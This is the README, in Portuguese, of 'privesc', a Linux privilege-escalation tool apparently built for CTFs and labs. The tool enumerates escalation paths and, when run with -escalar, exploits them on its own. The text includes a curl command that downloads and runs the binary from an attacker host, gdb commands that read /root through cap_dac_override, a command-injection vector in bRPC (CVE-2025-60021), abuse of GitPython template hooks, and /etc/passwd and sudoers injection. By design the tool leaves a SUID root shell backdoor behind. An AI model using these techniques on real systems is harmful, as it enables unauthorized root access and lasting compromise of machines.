# privesc — enumerador de escalada de privilégio local (Linux)

Enumera a superfície de escalada de um alvo Linux e, para cada binário que
aparece, casa contra o **GTFOBins embutido** e imprime o **comando literal** de
escalada. Emite NDJSON no contrato de [`../EVENTOS.md`](../EVENTOS.md), então o
`ctfmotor` absorve cada técnica confirmada como um `finding`.

É o par ferramenta↔motor do PEASS-ng: onde o `linpeas` cospe texto colorido para
humano ler, este devolve fato estruturado. E onde o `linpeas` é um script de
800 KB, este é um binário estático de ~3 MB que sobe por `scp` ou é servido pelo
`oobcatch` e buscado com `curl` de dentro da shell.

## O que faz — e o que não faz

**Faz:** enumera SUID/SGID, `sudo -l` (inclusive as regras que exigem senha,
quando há `-senha`), os `Defaults env_keep`/tags `SETENV` do sudo, capabilities,
cron, PATH, grupos perigosos, arquivos sensíveis graváveis, alvo de sudo
gravável, chave SSH legível, `/etc/shadow` legível, **serviços presos ao loopback
(127.0.0.1) — em especial o HTTP builtin do Apache bRPC com heap profiler
injetável, CVE-2025-60021**, versão de kernel e de sudo. Para cada binário casado
no GTFOBins, mostra o comando.

O vetor **bRPC (CVE-2025-60021)** veio da trainer-01: o `echo_server` do bRPC
rodava como root em `127.0.0.1:8000`, e `/pprof/heap?display=text&extra_options=`
concatena o parâmetro na linha do `jeprof` e a passa a um shell — um `;<cmd>;`
executa como root. O `privesc` enumera os serviços de loopback por `/proc/net/tcp`,
confirma o bRPC pelo banner e, com `-escalar`, faz root rodar o payload (shell
SUID em `/var/tmp`, porque `/tmp` costuma ser nosuid).

O vetor **unidade/timer systemd de root que executa arquivo que eu controlo**
(`privesc-systemd-exec`) veio da ctf-10 (Gantry): `gantry-usage-report.service`
rodava como root (sem `User=`, disparado a cada 60s por um `.timer`) e executava
`/opt/gantry/venv/bin/python` — um **symlink cujo dono era o usuário web**. O
script referenciado era root-owned e não-gravável; o furo estava no
**interpretador**. O `privesc` varre `/etc/systemd/system` e afins, lê o
`ExecStart` de cada `.service` de root, e para o executável e cada argumento
absoluto classifica dois subcasos: **arquivo regular gravável** e **symlink que
eu possuo** (testado por `Lstat`, nunca `Stat`, senão o dono do destino — root —
mascararia o do link). Com `.timer` homônimo o achado é `crit` (dispara sozinho);
sem timer é `high` (depende de root reiniciar a unidade). Com `-escalar`, reaponta
o symlink (ou grava/embrulha o arquivo) para um wrapper que roda o payload como
root e faz `exec` do destino original — transparente — e restaura no fim.
A pegadinha que o detector embute no `detail`: **`NoNewPrivileges` não protege
aqui**. Quem chega com o PoC de `sudo`/SUID e vê `no_new_privs=1` conclui "por aqui
não" e perde a máquina; mas o root executa o nosso arquivo diretamente, sem
setuid no caminho, então NNP é irrelevante para este vetor.

**Não faz por padrão:** executar a escalada. Sem `-escalar`, ele aponta e você
decide — que continua sendo o comportamento normal da ferramenta.

**Faz com `-escalar`:** dispara a escalada sobre o que ele mesmo achou, verifica
o resultado no alvo e instala uma shell SUID de root. Continua sem tocar no que
pode derrubar a máquina: exploit de kernel, `/etc/ld.so.preload`, grupo `disk` e
plantio no PATH nunca são tentados sozinhos, e cada exclusão vira nota dizendo
por quê.

## Uso

```bash
privesc                 # relatório de texto, ordenado por severidade
privesc -json           # NDJSON, um finding por técnica (para o motor)
privesc -fast           # pula a varredura de SUID no FS inteiro (shell frágil)
privesc -budget 90s     # teto de tempo da varredura de arquivos (padrão 45s)
privesc -no-cmds        # no texto, só a superfície, sem os comandos prontos
privesc -escalar        # EXECUTA a escalada e verifica o root
privesc -escalar -escalar-espera 3m   # aceita esperar o cron (padrão 2m)
privesc -senha-arquivo /tmp/s -escalar  # usa a senha já descoberta (ver abaixo)
```

## `-senha` — quando a senha já apareceu

Tudo aqui é `sudo -n`: sem senha, o sudo não pergunta e a shell reversa não
trava. Só que a senha do usuário é o achado mais comum de CTF — sai de um
`.env`, de um `wp-config.php`, do `hashcrack` sobre o `/etc/shadow` — e sem
poder usá-la a ferramenta ficava cega justamente onde o operador já tinha o que
precisava. Com `-senha` (ou `-senha-arquivo`, preferível: argv de processo é
legível por qualquer um), mudam três coisas:

- o `sudo -l` roda de novo **com** senha, e aparecem as regras que exigem senha —
  antes elas eram invisíveis;
- regra de sudo com senha vira vetor de escalada como qualquer outra;
- `su root` entra na fila, porque a senha descoberta pode ser a de root mesmo
  quando o sudo recusa este usuário.

Três cuidados que o desenho impõe:

1. **A senha nunca vai no argv do sudo.** Argv é legível em `/proc/PID/cmdline`.
   Ela vai por um helper de askpass (`SUDO_ASKPASS` + `sudo -A`) e, se o sudo do
   alvo não tiver askpass, pelo stdin (`sudo -S`) — e aí ela é a primeira linha,
   deixando o resto do stdin para a técnica que já o usa (`make -f -`).
2. **A senha é validada UMA vez**, antes de qualquer vetor. Repetir senha errada
   em cada vetor é erro de autenticação em série, e alvo com `pam_faillock`
   tranca a conta: a ferramenta perderia a máquina sozinha. Se a validação falha,
   nenhum vetor de sudo a repete — mas o `su root` ainda é tentado uma vez.
3. **A senha aparece no relatório, por extenso.** O argv vai inteiro no evento
   `begin` do NDJSON, que o motor grava em disco. Ela já saiu redigida, e o efeito
   era um comando que não se reexecutava — quem fosse reproduzir a escalada tinha
   de lembrar a senha. Ela é resultado da máquina, e o relatório existe para
   entregar o resultado.

## `-escalar` — da enumeração ao root

O objetivo **não** é abrir uma shell de root. Comando de GTFOBins abre shell
interativa (`sudo find . -exec /bin/sh \;`), e shell interativa presa ao stdin de
um processo que ninguém está olhando não serve para nada. O objetivo é rodar
**um** comando como root, uma vez, e usar esse tiro único para instalar uma cópia
SUID de `/bin/bash` — que fica disponível depois, sem terminal, e é verificável.

Por isso o payload é sempre o mesmo script, num caminho sem espaço nem
metacaractere: cada técnica só precisa executar um caminho fixo, e o inferno de
aspas aninhadas (shell dentro de `awk` dentro de `sudo`) desaparece — nada aqui
passa por shell, tudo é `argv` direto.

**Ordem de tentativa**, do mais barato e menos invasivo ao mais caro:

| ordem | vetor | o que faz |
|---|---|---|
| 1 | `sudo:ALL` | `sudo -n <payload>` |
| 2 | `senha:su-root` | `su root -c <payload>` num pty, com a senha do `-senha` |
| 3 | `sudo:<bin>` | a forma não-interativa do binário (com senha, se houver) |
| 4 | `sudo-env:<VAR>` | variável preservada pelo sudo, nas duas formas (ver abaixo) |
| 5 | `suid:<bin>` | o binário setuid de dono root |
| 6 | `cap:<bin>` | interpretador com `cap_setuid`, chamando `setuid(0)` antes |
| 7 | `sudo-escrevivel:<arq>` | o alvo do sudo é gravável: reescreve, roda, **restaura** |
| 8 | `grupo:docker` | container com `/` montado, usando imagem JÁ presente |
| 9 | `sudo-escrita:<bin>` | primitiva de escrita como root → regra em `sudoers.d` |
| 10 | `escrita:/etc/passwd` | linha de uid 0 + `su` (com pty, ver abaixo) |
| 11 | `cron:<script>` | anexa ao script, espera, **restaura o arquivo** |

**Nada é dado como bom por parecer bom.** Depois de cada tentativa há verificação
independente: o arquivo existe, tem bit setuid, é do uid 0, e executa `id -u`
devolvendo 0. Só o que passa nas quatro vira `privesc-root`. Sem isso, o motor
absorveria "root obtido" de uma técnica que falhou calada — mentira pior que
silêncio.

### Três coisas que só se descobrem medindo

Estas não são teoria; foram medidas num Debian 12 e mudaram o desenho:

- **`#!/bin/sh -p` no payload.** Quando quem executa é um binário SUID, o euid
  chega em 0, mas o `sh` — dash e bash igualmente — devolve o euid ao uid real
  assim que inicia, a não ser com `-p`. Com o script sem `-p`, `find -exec` dá
  `uid=1000` sem euid nenhum; com `-p`, dá `euid=0(root)`.
- **Metade das entradas "suid" do GTFOBins não escala em distro atual.** As que
  passam por `system()` (`awk`, `tar`, `zip`, `make`, `nmap`, `vim`, `lua`) caem
  no mesmo problema: `system()` é `sh -c`, e o shell larga o privilégio antes de
  rodar o payload. Com gawk setuid-root, `gawk 'BEGIN{system("id")}'` devolve
  `uid=1000` e nada mais. Elas continuam valendo por `sudo` (onde o ruid também
  é 0) e continuam no relatório para uso interativo — mas o `-escalar` não as
  tenta, e diz que não tentou. Em SUID, os interpretadores usam `execv`/`exec`
  em vez de `system`, justamente para não perder o euid no caminho.
- **`sudoers` gravável não é vetor.** O `sudo` recusa arquivo *ou diretório* de
  sudoers com escrita para grupo/outros e desliga a si mesmo ("no valid sudoers
  sources found"). Escrever ali como usuário comum não escala e ainda quebra o
  sudo enquanto a linha estiver no arquivo. Só serve quando a escrita é feita
  **já como root** — que é a via `sudo-escrita:<bin>` da tabela.
- **`LD_PRELOAD=x sudo cmd` não funciona em sudo ≥1.9**, mesmo com
  `env_keep += LD_PRELOAD` e mesmo com `!env_reset`: medido num Debian 12 com
  sudo 1.9.13p3, o sudo apaga `LD_*`/`DYLD_*` vindas do ambiente, sempre. O que
  passa é `sudo LD_PRELOAD=x cmd` — a variável no argv do sudo — aceita tanto
  pela tag `SETENV` quanto pelo próprio `env_keep`, que autoriza defini-la na
  linha de comando. Como em sudo antigo (o que se acha em CTF) vale a forma dos
  writeups, o `-escalar` tenta **as duas** e deixa a verificação decidir. As
  outras variáveis preservadas (`BASH_ENV`, `ENV`) passam pelas duas formas.

### Detalhes que valem nota

- **`/etc/passwd` gravável** precisa de terminal: `su` lê a senha de `/dev/tty`,
  não do stdin. Há um pty mínimo em syscall pura (`pty.go`) para isso, e um
  `crypt(3)` MD5 em Go puro (`md5crypt.go`) para gerar o hash sem depender do
  alvo — `openssl` some em imagem enxuta, o módulo `crypt` do Python foi removido
  no 3.13, e o `crypt()` do Perl devolve DES que libxcrypt novo recusa.
- **O que é desfeito:** regra de sudoers, linha de `/etc/passwd` e script de cron
  voltam ao original ao fim, sempre. A limpeza roda **depois** da verificação —
  antes, ela derrubaria o próprio acesso recém-obtido.
- **O que fica:** a shell SUID em `/tmp` e `/var/tmp` (duas casas porque `/tmp`
  com `nosuid` ignora o bit em silêncio). É backdoor, e por isso o caminho e o
  `rm` de limpeza vão no relatório em vez de ficarem implícitos.
- **Sem `-escalar-espera`** (ou com `0`), o vetor de cron não é tentado: ele
  seguraria o orçamento esperando algo que talvez não venha.

### Entrega ao alvo

```bash
# no atacante:
oobcatch -p 8000 -d programas/privesc
# na shell do alvo:
curl -s http://<TUN0>:8000/privesc -o /tmp/.p && chmod +x /tmp/.p && /tmp/.p -json
```

Com o `ctfmotor`, isso é automático: ao pegar uma shell no `revlistener`, o motor
testa a shell (quem é, que sistema, que downloaders existem), serve o binário,
manda buscá-lo pelo caminho que o alvo TEM e absorve os `finding`. Com
`ctfmotor -escalar`, o binário é entregue já com `-escalar` (ver a seção
"Escalador" no README do motor).

## Capability de DAC: ler o que é de root sem ser root (Lab-A)

`getcap -r /` devolvendo

```
/usr/bin/gdb cap_dac_override=ep
```

é o achado mais mal interpretado do repertório, e o `privesc` errava nele até
2026-07-28. `cap_dac_override` faz o processo **ignorar dono, grupo e modo** de
qualquer arquivo — leitura, escrita e execução. `cap_dac_read_search` é a metade
dela (só leitura e travessia de diretório). Em nenhum dos dois o uid muda:
**isso não é shell root**, e um relatório que diz que é está errado.

O que decide o alcance é o BINÁRIO. Numa ferramenta que só lê o arquivo dela,
a capability não leva a lugar nenhum; num **interpretador** — `gdb` (que embute
Python), `python`, `perl`, `ruby`, `php`, `node` — quem escolhe o caminho do
arquivo passa a ser você, e a capability vira leitura (e, com `override`,
escrita) arbitrária.

O erro anterior era de catálogo: a seção `capabilities` do GTFOBins só cobre
`cap_setuid`, então o achado do `gdb` saía com um `os.setuid(0)` que o kernel
recusa — a capability que ele tem é outra. Agora o achado traz a análise e o
comando que funciona ([capdac.go](capdac.go)):

```bash
gdb -nx -q -ex "set pagination off" \
    -ex "python import os; [print(f) for f in os.listdir('/root')]" -ex quit
gdb -nx -q -ex "set pagination off" -ex "python print(open('/root/root.txt').read())" -ex quit
```

Os dois caminhos são percorridos por ordem de invasividade, e em fases
diferentes:

1. **Leitura, na ENUMERAÇÃO** (sem `-escalar`, junto do resto da busca). Ler não
   escreve nada no alvo, então cabe na fase de enumeração pelo mesmo motivo que
   ler `/etc/passwd` cabe. Assim que a capability é descoberta, o `privesc` lista
   `/root`, escolhe os candidatos a flag e lê. Sai como `privesc-leitura-root`
   (`high`), `flag-root` (`crit`) e `loot-root` (`crit`) — o texto diz que o uid
   não mudou, porque não mudou.

   **O nome do arquivo vem da listagem, nunca de uma lista fixa.** Na Lab-A a
   flag se chamava `r0Ot.txt`: qualquer palpite ancorado em `/root/root.txt`
   teria passado ao lado dela com a leitura funcionando perfeitamente. Os nomes
   canônicos entram junto, para o caso de a listagem vir cortada; dotfile e
   script ficam de fora, porque cada leitura é uma execução no alvo.

2. **Root de verdade, com `-escalar`** e só com `cap_dac_override` (que também
   escreve): a capability grava a regra em `/etc/sudoers.d/zz<tag>` e o `sudo -n`
   faz o resto. É o mesmo caminho reversível que o escalador já usa para "sudo
   que escreve arquivo", com a mesma limpeza no fim.

A separação importa: numa máquina sem caminho para uid 0 — o caso da Lab-A — a
flag de root sai na primeira passada, sem `-escalar` e sem tocar em nada.

## Severidade

| sev | quando |
|---|---|
| `crit` | escalada direta: sudo NOPASSWD com técnica GTFOBins, alvo de sudo NOPASSWD gravável, variável perigosa preservada com NOPASSWD, `/etc/passwd` gravável, grupo docker/lxd/disk |
| `high` | escalada com um passo a mais: SUID-root com técnica, o mesmo do `crit` porém exigindo senha, chave SSH legível, cron gravável, `/etc/shadow` legível |
| `med` | candidato: SUID fora da lista comum (o binário que o autor do CTF plantou), PATH de sistema gravável |
| `low` | SUID esperado da distribuição, registrado para completude |
| `info` | versão de kernel/sudo — insumo para busca de CVE à mão |

Binário SUID **fora da lista comum** sobe para `med` de propósito: é o candidato
clássico de CTF (leia/reverse o binário), e afogá-lo entre os `passwd`/`su`/`mount`
esperados esconderia justamente o que importa.

## O dataset

`gtfobins.json` (~150 KB) é o catálogo do [GTFOBins](https://gtfobins.github.io)
reduzido às técnicas que **escalam** privilégio — contextos `sudo`, `suid` e
`capabilities` — e embutido no binário via `go:embed`. Vai embutido porque o
`privesc` roda dentro do alvo, sem rede de saída garantida.

Regenerar (quando o GTFOBins publicar técnicas novas):

```bash
cd programas/privesc && go run ./gerar          # baixa do GitHub
cd programas/privesc && go run ./gerar -tar x.gz # a partir de um tarball local
```

O gerador tem um parser do subconjunto de YAML usado pelo GTFOBins (o repositório
não tem dependência de YAML, e não valia trazer uma) e **confere os totais** que
extraiu: se o parser começar a perder entradas em silêncio, ele falha antes de
gravar, em vez de substituir o dataset bom por um menor com cara de completo.
Resolve os apelidos do catálogo (`awk`→`mawk`, `vi`→`vim`) e a degradação de
versão no casamento (`python3.11`→`python3`→`python`).

## Regra de sudo com curinga e análise do script (trainer-03)

`sudoscript.go` cobre a forma `NOPASSWD: /usr/bin/python3 /opt/deploy.py *`, em que o sudoers
fixa o comando e deixa o **argv extra** sob controle do usuário.

Duas coisas mudam em relação ao tratamento genérico de `sudo -l`:

1. **as técnicas do GTFOBins para o interpretador NÃO se aplicam.** `sudo python3 -c ...` é
   recusado, porque a regra casa o argv inteiro. Reportá-las era um falso positivo caro;
2. **o script é lido** e casado contra um catálogo de sinks — as construções que transformam
   argv controlado em execução como root:

| ftype | sink |
|---|---|
| `privesc-gitpython-multioptions` | `Repo.clone_from(multi_options=…)` |
| `privesc-git-clone-argv` | `git clone` com opção vinda do argv |
| `privesc-script-shell-argv` | `os.system` / `shell=True` concatenando argv |
| `privesc-script-eval-argv` | `eval` / `exec` de argv |
| `privesc-script-desserializacao` | `pickle.loads` / `yaml.load` de arquivo do argv |
| `privesc-script-extracao` | `extractall` / `unpack_archive` de arquivo do argv |

Cada sink exige **dois sinais** (o padrão e a presença de argv) para não casar em qualquer
script que use a biblioteca. Sem sink conhecido o achado é explícito
(`privesc-sudo-curinga-sem-sink`), nunca silêncio.

### GitPython: o CVE clássico não basta em versão atual

GitPython **>= 3.1.30** recusa `--upload-pack`, `-u`, `--config` e `-c` em `multi_options`.
A blocklist mira o **transporte** e deixa passar **`--template=<dir>`**, que copia os hooks
para o repositório clonado — e o `post-checkout` roda como root ao final do clone.

Pré-condição: o repositório de origem precisa de **ao menos um commit** na branch pedida.
Repositório vazio clona sem checkout e o hook nunca dispara.

Sob `-escalar`, `viaGitPythonTemplate` tenta os dois caminhos (barato primeiro) e verifica
root entre eles. Validado em `labs/lab-pharmacy`, obtendo `euid=0` automaticamente.

### Convenção de leitura dos achados

`Alvo` carrega o **script**; `Var` carrega o **interpretador**. A invocação que o sudoers
aceita é a concatenação dos dois (`sudo /usr/bin/python3 /opt/deploy.py`). Consumidor que usar
só o `Alvo` monta um comando recusado — foi esse o defeito que o lab pegou.

## Vetores do ctf-01 "Bonsai" (Android/redroid)

- **`privesc-su-android`** (novo, detectado por `suid.go`): `su` setuid-root em caminho de
  system do Android (`/system/xbin/su`, …) dá **root sem senha** via `su 0 <cmd>`/`su root <cmd>`
  em imagens de eng-build/`ro.debuggable=1` (redroid). O classificador comum rebaixaria `su` a
  "SUID esperado" (LOW); a detecção pelo caminho de system o promove a HIGH.
  - Precondição: uid atual no grupo que executa o su (tipicamente `shell`, uid 2000).
  - Mitigação: `ro.adb.secure=1`, remover `su`, build `user`.
  - Execução (`-escalar`): `su 0 id`. Teste: `TestEhSuAndroid`.

- **`redroid-healthd` selftest hook** (documentado; detecção só parcialmente automatizável):
  um daemon **root no host de gerência** lê `getprop bonsai.selftest.hook` do device e roda
  `bash $DATA_DIR/selftest/<sufixo>.sh` como root. Vetor: quem controla a property (uid 2000
  via `setprop`, ou root no device) e pode escrever em `$DATA_DIR/selftest` (volume
  compartilhado) obtém **RCE root**. Generaliza a classe "processo root executa script cujo
  NOME/caminho vem de entrada controlável, a partir de um diretório gravável/compartilhado".
  - Precondição: daemon ativo (pollando o device) + local gravável no `$DATA_DIR/selftest`.
  - Mitigação: canonicalizar o caminho (recusar `..`/`/`), não executar entrada de device não
    confiável, não rodar como root.
  - Reproduzido e provado em `labs/lab-bonsai/` (RCE root de ponta a ponta com o binário real).
